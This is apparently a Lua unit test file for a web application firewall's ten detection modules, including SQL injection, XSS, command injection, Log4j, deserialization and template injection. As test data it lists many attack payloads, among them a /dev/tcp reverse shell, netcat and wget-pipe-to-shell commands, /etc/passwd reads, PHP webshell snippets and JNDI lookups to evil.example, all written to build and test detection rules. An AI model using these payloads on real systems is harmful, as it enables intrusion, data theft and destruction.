-- M7-08 / §9.14, §10.8: the ten built-in modules. Every module gets attacks it must catch, in the
-- encodings attackers use, and ordinary input it must let through. The corpus of M7-11 measures the
-- rates; these cases pin the behaviour of each rule. SQL injection and XSS are judged by
-- libinjection, which the unit tests replace with a fake that records what it was asked.
local decode = require('cdn.waf.decode')
local engine = require('cdn.waf.engine')

local detections
local detector = {
    sqli = function(value) detections[#detections + 1] = { 'sqli', value }; return value:find("' or '1'='1", 1, true) ~= nil end,
    xss = function(value) detections[#detections + 1] = { 'xss', value }; return value:find('<script', 1, true) ~= nil end,
}

local function b64(text)
    local alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
    local out = {}
    for i = 1, #text, 3 do
        local a, b, c = text:byte(i, i + 2)
        local n = a * 65536 + (b or 0) * 256 + (c or 0)
        local chars = {}
        for j = 3, 0, -1 do
            local index = math.floor(n / 64 ^ j) % 64 + 1
            chars[#chars + 1] = alphabet:sub(index, index)
        end
        if not b then chars[3], chars[4] = '=', '=' elseif not c then chars[4] = '=' end
        out[#out + 1] = table.concat(chars)
    end
    return table.concat(out)
end

-- check runs one module on a value the way the engine does and returns the snippet or nil.
local function check(id, value, kind, name)
    local module = engine.BY_ID[id]
    assert.is_truthy(module, id)
    local item = { kind = kind or 'arg', name = name and name:lower(), value = value }
    assert.is_truthy(module.kinds[item.kind], id .. ' does not look at ' .. item.kind)
    local view = decode.new(value):view(module.steps_list)
    return module.check(view, item, { detector = detector })
end

local function caught(id, value, kind, name)
    assert.is_truthy(check(id, value, kind, name), id .. ' should catch: ' .. value)
end

local function passed(id, value, kind, name)
    assert.is_nil(check(id, value, kind, name), id .. ' should pass: ' .. value)
end

describe('M7-08 modules', function()
    before_each(function() detections = {} end)

    it('has the ten modules of the specification, each with its own attack type', function()
        local ids = {}
        for _, module in ipairs(engine.MODULES) do ids[#ids + 1] = module.id end
        assert.are.same({ 'sqli', 'xss', 'file_upload', 'file_include', 'cmd_injection', 'java_code',
            'java_deserialization', 'php_code', 'php_deserialization', 'ssti' }, ids)
        local attacks = {}
        for _, module in ipairs(engine.MODULES) do
            assert.is_nil(attacks[module.attack])
            attacks[module.attack] = true
        end
    end)

    describe('sqli and xss (libinjection)', function()
        it('hand libinjection the value after URL, entity and escape decoding, byte for byte', function()
            caught('sqli', "1%27%20or%20%271%27%3D%271")
            assert.are.same({ 'sqli', "1' or '1'='1" }, detections[1])
            caught('xss', '%3Cscript%3Ealert(1)%3C/script%3E')
            caught('xss', '&lt;script&gt;alert(1)')
            caught('xss', '\\u003cscript\\u003e')
            passed('xss', 'hello world')
            -- What libinjection does not look for, which the module adds: script URIs and slash-separated handlers.
            caught('xss', 'javascript:alert(1)')
            caught('xss', 'JaVaScRiPt:alert(1)')
            caught('xss', '<a href="jav&#x09;ascript:alert(1)">x</a>')
            caught('xss', 'data:text/html;base64,PHNjcmlwdD4=')
            caught('xss', '<img/src=x/onerror=alert(1)>')
            passed('xss', 'javascript: the good parts')
            passed('xss', 'I wrote a < b and c > d on x = 5')
            passed('xss', 'data:image/png;base64,iVBORw0KGgo=')
            passed('sqli', 'plain text')
        end)

        it('treat a failure of the library as a finding, never as clean', function()
            local failing = { sqli = function() return nil, 'libinjection detection failed' end }
            local module = engine.BY_ID.sqli
            local hit, err = module.check('x', {}, { detector = failing })
            assert.is_nil(hit)
            assert.are.equal('libinjection detection failed', err)
        end)
    end)

    describe('file_upload', function()
        it('catches a name that a server would execute, however it is hidden', function()
            for _, name in ipairs({ 'shell.php', 'a.PHP', 'x.phtml', 'x.php5', 'a.jsp', 'a.aspx', 'run.sh', 'x.exe',
                'shell.php.jpg', 'shell.jpg.php', 'shell.php.', 'shell.php ', 'shell.php%00.jpg', 'shell.php::$DATA',
                '.htaccess', '.user.ini', 'dir/../shell.php', 'C:\\x\\shell.asp', 'a.PhP7' }) do
                caught('file_upload', name, 'filename')
            end
        end)
        it('lets ordinary names through, also names that only contain an extension word', function()
            for _, name in ipairs({ 'photo.jpg', 'report.pdf', 'archive.tar.gz', 'my.php.notes.txt.bak', 'php', 'phpbook.png',
                'a.config.json', 'install', 'readme', '.gitignore', '' }) do
                if name ~= '' then
                    -- `my.php.notes.txt.bak` has `php` as a middle extension and is refused: the server may pick it.
                    if name == 'my.php.notes.txt.bak' then caught('file_upload', name, 'filename')
                    else passed('file_upload', name, 'filename') end
                end
            end
        end)
        it('catches a program inside what claims to be a picture', function()
            caught('file_upload', 'GIF89a<?php system($_GET[0]); ?>', 'file_head')
            caught('file_upload', '\255\216\255\224<%@ page import="java.io.*" %>', 'file_head')
            caught('file_upload', '#!/bin/sh\nrm -rf /', 'file_head')
            passed('file_upload', 'GIF89a\1\0\1\0\128\0\0', 'file_head')
            passed('file_upload', 'Hello, here is my CV.', 'file_head')
        end)
    end)

    describe('file_include', function()
        it('catches directory traversal, encoded, doubled and with backslashes', function()
            for _, value in ipairs({ '../../etc/passwd', '..%2f..%2f..%2fetc%2fpasswd', '%252e%252e%252f%252e%252e%252fx',
                '....//....//etc/hosts', '..\\..\\windows\\win.ini', '..;/..;/x', '/etc/passwd', 'file=/proc/self/environ',
                'c:\\windows\\system32\\cmd.exe', '/var/log/apache2/access.log' }) do
                caught('file_include', value)
            end
        end)
        it('catches the stream wrappers of PHP and a remote script in an include parameter', function()
            caught('file_include', 'php://filter/convert.base64-encode/resource=index.php')
            caught('file_include', 'php://input')
            caught('file_include', 'phar:///tmp/x.phar/a')
            caught('file_include', 'data://text/plain;base64,PD9waHA=')
            caught('file_include', 'expect://id')
            caught('file_include', 'http://evil.example/shell.txt', 'arg', 'page')
            caught('file_include', 'http://evil.example/x?', 'arg', 'file')
        end)
        it('lets ordinary values through, also a link in a parameter that is not an include', function()
            for _, value in ipairs({ 'index.html', 'images/a.png', '../up.png', 'a/b/c', 'my notes', 'http://example.com/' }) do
                passed('file_include', value)
            end
            passed('file_include', 'http://example.com/page.php', 'arg', 'redirect')
            passed('file_include', 'https://example.com/docs', 'arg', 'page')
        end)
        it('reads overlong UTF-8 slashes, and a data URI of an image is no file', function()
            caught('file_include', '..%c0%af..%c0%afetc/passwd')
            passed('file_include', 'data:image/png;base64,iVBORw0KGgo=')
            caught('file_include', 'data:text/plain;base64,PD9waHAgPz4=')
        end)
        it('a path with .. in it is an attack, as no client sends one', function()
            caught('file_include', '/static/../../etc/passwd', 'path')
            caught('file_include', '/a/%2e%2e/b', 'path')
            passed('file_include', '/static/a.js', 'path')
        end)
    end)

    describe('cmd_injection', function()
        it('catches a separator followed by a command', function()
            for _, value in ipairs({ '127.0.0.1; cat /etc/passwd', '1|id', 'a && whoami', 'a || uname -a', 'x`id`',
                '$(whoami)', 'a;ls -la',  '8.8.8.8\nid', 'a|nc 10.0.0.1 4444', 'a;wget http://x/s.sh -O- | sh',
                '; /bin/bash -c "id"', 'x; ping -c 3 10.0.0.1', 'a;c\'a\'t /etc/passwd', 'a;${IFS}cat',
                '%3Bcat%20/etc/passwd', 'a; sleep 5', '|| powershell -enc AAAA', 'cmd.exe /c dir',
                'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1', 'a; echo $PATH' }) do
                caught('cmd_injection', value)
            end
        end)
        it('does not take inline code between backticks for a command unless the command is a strong one', function()
            passed('cmd_injection', 'Is `echo $HOME` safe to run?')
            caught('cmd_injection', 'x`id`')
            caught('cmd_injection', 'x`cat /etc/passwd`')
        end)
        it('lets prose, names and ordinary parameters through', function()
            for _, value in ipairs({ 'cat food', 'Tom & Jerry', 'rock; paper; scissors', 'a=1&id=5&type=2', 'ls',
                'the cat; the dog', 'salt | pepper', 'idle', 'AT&T', 'Q&A: how to', 'ping pong', 'one | cat | two',
                'black & white id', 'foo; bar' }) do
                passed('cmd_injection', value)
            end
        end)
    end)

    describe('java_code', function()
        it('catches Log4j lookups, also hidden behind nested lookups and case lookups', function()
            for _, value in ipairs({ '${jndi:ldap://evil.example/a}', '${${::-j}ndi:rmi://x/a}', '${${lower:j}ndi:ldap://x/a}',
                '${${env:NaN:-j}ndi${env:NaN:-:}ldap://x/a}', '${j${::-n}di:dns://x}', '%24%7Bjndi%3Aldap%3A%2F%2Fx%2Fa%7D',
                '${${upper:j}${upper:n}di:ldap://x}', 'jndi:ldap://x/a' }) do
                caught('java_code', value)
            end
        end)
        it('catches OGNL, SpEL and class loader injection', function()
            caught('java_code', "%{(#_memberAccess['allowStaticMethodAccess']=true)}")
            caught('java_code', "${T(java.lang.Runtime).getRuntime().exec('id')}")
            caught('java_code', 'class.module.classLoader.resources.context.parent.pipeline.first.pattern=x')
            caught('java_code', 'new java.lang.ProcessBuilder("id").start()')
            caught('java_code', "#cmd='id',#iswin=(@java.lang.System@getProperty('os.name'))")
        end)
        it('lets ordinary text through', function()
            for _, value in ipairs({ 'I love Java and class diagrams', '${name}', 'price: ${amount}', 'use #hashtag', 'jndi is a word', 'a${b}c' }) do
                passed('java_code', value)
            end
        end)
    end)

    describe('java_deserialization', function()
        local stream = '\172\237\0\5sr\0:org.apache.commons.collections.functors.InvokerTransformer\0\0'

        it('catches a serialized stream that names a gadget class, raw, in hex and in base64', function()
            caught('java_deserialization', stream, 'body')
            caught('java_deserialization', b64(stream), 'cookie', 'rememberme')
            assert.are.equal('rO0AB', b64(stream):sub(1, 5))
            local hex = stream:gsub('.', function(c) return string.format('%02x', c:byte()) end)
            caught('java_deserialization', hex)
            caught('java_deserialization', '%AC%ED%00%05sr%00:org.apache.commons.collections.functors.InvokerTransformer', 'body')
        end)
        it('reads base64 with a plus sign, which the URL step turned into a blank', function()
            local payload = '\172\237\0\5\0\0\251\239\190sr\0:org.apache.commons.collections.functors.InvokerTransformer'
            local encoded = b64(payload)
            assert.is_truthy(encoded:find('+', 1, true))
            caught('java_deserialization', encoded, 'cookie', 'a')
        end)
        it('lets a serialized stream through when it names no gadget (a session)', function()
            local session = '\172\237\0\5sr\0\17java.util.HashMap\5\7\218\193\195\22`\209\3\0\2F\0\nloadFactorI\0\tthreshold'
            passed('java_deserialization', session, 'body')
            passed('java_deserialization', b64(session), 'cookie', 'session')
        end)
        it('catches Fastjson and Jackson type markers and XMLDecoder', function()
            caught('java_deserialization', '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://x/a"}', 'body')
            caught('java_deserialization', '{"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}}', 'body')
            caught('java_deserialization', '<java version="1.8"><object class="java.lang.ProcessBuilder"><array class="java.lang.String" length="1"></array></object></java>', 'body')
            passed('java_deserialization', '{"@type":"MyDto","name":"x"}', 'body')
            passed('java_deserialization', '<java>coffee</java>', 'body')
            -- A JSON parser hands the member and its value apart.
            caught('java_deserialization', 'com.sun.rowset.JdbcRowSetImpl', 'json_value', '@type')
            passed('java_deserialization', 'MyDto', 'json_value', '@type')
        end)
    end)

    describe('php_code', function()
        it('catches PHP source and calls that run a string', function()
            for _, value in ipairs({ '<?php system($_GET["c"]); ?>', '<?= `id` ?>', "eval($_POST['x'])", "eval(base64_decode('ZWNobyAx'))",
                "assert($_REQUEST['a'])", "system('id')", "passthru($cmd)", "shell_exec('ls')", 'call_user_func($_GET[1], 2)',
                "preg_replace('/x/e', $_GET[1], 'x')", '-d allow_url_include=on -d auto_prepend_file=php://input',
                "create_function('', $_POST[1])", "exec  ( 'whoami' )", '%3C%3Fphp%20phpinfo()%3B' }) do
                caught('php_code', value)
            end
        end)
        it('lets ordinary text and other languages through', function()
            for _, value in ipairs({ 'the php language', '<?xml version="1.0"?>', 'system(s) integration', 'please execute (soon)',
                'regex.exec(s)', 'assertion (strong)', 'print(x)', 'a <b> c', 'evaluate (this)' }) do
                passed('php_code', value)
            end
        end)
    end)

    describe('php_deserialization', function()
        it('catches a serialized object of a gadget class, raw and in base64', function()
            caught('php_deserialization', 'O:32:"Monolog\\Handler\\SyslogUdpHandler":1:{s:6:"socket";N;}')
            caught('php_deserialization', 'O:40:"Illuminate\\Broadcasting\\PendingBroadcast":0:{}')
            caught('php_deserialization', 'O:10:"SoapClient":0:{}', 'cookie')
            caught('php_deserialization', b64('O:32:"Monolog\\Handler\\SyslogUdpHandler":1:{s:6:"socket";N;}'), 'cookie', 'data')
        end)
        it('lets a serialized object of an ordinary class through', function()
            passed('php_deserialization', 'O:8:"stdClass":1:{s:1:"a";i:1;}')
            passed('php_deserialization', 'a:2:{i:0;s:1:"a";i:1;s:1:"b";}')
            passed('php_deserialization', 'O:6:"MyUser":2:{s:2:"id";i:7;s:4:"name";s:3:"Bob";}')
            passed('php_deserialization', 'I wrote O: and then "ClassName" but it is no object')
        end)
    end)

    describe('ssti', function()
        it('catches the arithmetic probe of every engine', function()
            for _, value in ipairs({ '{{7*7}}', '{{ 7 * 7 }}', '${7*7}', '#{7*7}', '*{7*7}', '<%= 7*7 %>', "{{7*'7'}}", '@(7*7)', '${{7*7}}', '%7B%7B7*7%7D%7D' }) do
                caught('ssti', value)
            end
        end)
        it('catches the internals of a template language and calls to the system', function()
            for _, value in ipairs({ "{{''.__class__.__mro__[1].__subclasses__()}}", "{{request.application.__globals__}}",
                "{% import os %}{{ os.popen('id').read() }}", "{{_self.env.registerUndefinedFilterCallback('exec')}}",
                "${T(java.lang.Runtime).getRuntime().exec('id')}", '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
                '{php}system("id");{/php}', '#set($x=$class.inspect("java.lang.Runtime"))', "<%= system('id') %>",
                "{{cycler.__init__.__globals__.os.popen('id').read()}}", "{{ lipsum.__globals__ }}" }) do
                caught('ssti', value)
            end
        end)
        it('lets placeholders and ordinary braces through', function()
            for _, value in ipairs({ 'Hello {{name}}', '{{ user.name }}', '${price}', '{{#each items}}x{{/each}}', 'a {b} c',
                '<% if x %>', 'literal {% raw %}', 'cost: #{amount}', '{{ 7 }}', '{{ a*b }}' }) do
                passed('ssti', value)
            end
        end)
    end)
end)
